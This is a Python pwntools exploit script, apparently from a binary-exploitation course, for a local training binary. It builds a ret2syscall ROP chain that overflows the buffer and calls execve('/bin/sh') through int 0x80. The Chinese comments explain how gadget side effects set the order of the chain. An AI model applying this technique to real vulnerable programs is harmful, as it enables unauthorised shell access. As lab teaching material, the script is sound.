#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CLS-03 ret2syscall 利用脚本（静态链接）
========================================
目标：不依赖 libc 函数，直接用 ROP gadget 发起 int 0x80 系统调用
      execve("/bin/sh", NULL, NULL)。

i386 Linux 系统调用约定：
      eax = 调用号 11 (0xb)
      ebx = 第 1 参数 -> "/bin/sh" 地址
      ecx = 第 2 参数 -> 0 (argv=NULL)
      edx = 第 3 参数 -> 0 (envp=NULL)
      int 0x80 触发软中断进入内核

关键工程细节（gadget 副作用决定链顺序）：
      本机 glibc 2.31 静态库中没有裸 "pop ecx ; ret"，可用形态为
      "pop ecx ; add al, 0xf6 ; ret"，其 add 会改写 eax 低 8 位。
      因此必须先设置 ecx/edx/ebx，最后再 pop eax=0xb，避免系统调用号被污染。
"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent.parent / "common"))
import pwnkit                                        # noqa: E402
from pwn import p32, log                            # noqa: E402

BINARY = str(Path(__file__).resolve().parent / "ret2syscall")


def main() -> int:
    elf = pwnkit.setup(BINARY)
    pwnkit.assert_offset(BINARY, pwnkit.CANONICAL_OFFSET)

    # ---- 全部 gadget / 字符串地址动态解析，不硬编码 ----
    pop_eax = pwnkit.find_gadget(BINARY, "pop eax ; ret")
    pop_edx_ebx = pwnkit.find_gadget(BINARY, "pop edx ; pop ebx ; ret")
    # ecx 无裸 gadget，接受 "pop ecx ; add al, N ; ret"（add 仅动 eax/al）
    pop_ecx, pop_ecx_insn = pwnkit.find_gadget_re(
        BINARY, r"pop ecx ; add al, 0x[0-9a-f]+ ; ret"
    )
    int80 = pwnkit.find_gadget(BINARY, "int 0x80")
    binsh = next(elf.search(b"/bin/sh\x00"))

    log.info(f"pop eax ; ret            @ {pop_eax:#x}")
    log.info(f"{pop_ecx_insn!r:32} @ {pop_ecx:#x}")
    log.info(f"pop edx ; pop ebx ; ret  @ {pop_edx_ebx:#x}")
    log.info(f"int 0x80                 @ {int80:#x}")
    log.info(f'"/bin/sh"                @ {binsh:#x}')

    payload = b"A" * pwnkit.CANONICAL_OFFSET
    # 1) ecx = 0（其 add 副作用先于 eax 赋值，无影响）
    payload += p32(pop_ecx) + p32(0)
    # 2) edx = 0, ebx = "/bin/sh"
    payload += p32(pop_edx_ebx) + p32(0) + p32(binsh)
    # 3) 最后设置 eax = 11，保证调用号不被任何副作用污染
    payload += p32(pop_eax) + p32(0xB)
    # 4) 软中断
    payload += p32(int80)

    io = pwnkit.start(BINARY)
    io.recvline()
    io.sendline(payload)

    ok, data = pwnkit.check_shell(io)
    print(data.decode("utf-8", "replace"))
    pwnkit.save_evidence(__file__, f"run_{pwnkit.stamp()}.log",
                         data.decode("utf-8", "replace"))

    if ok:
        log.success("ret2syscall 经 int 0x80 execve 成功拿到 shell")
        return 0
    log.failure("ret2syscall 利用失败")
    return 1


if __name__ == "__main__":
    sys.exit(main())
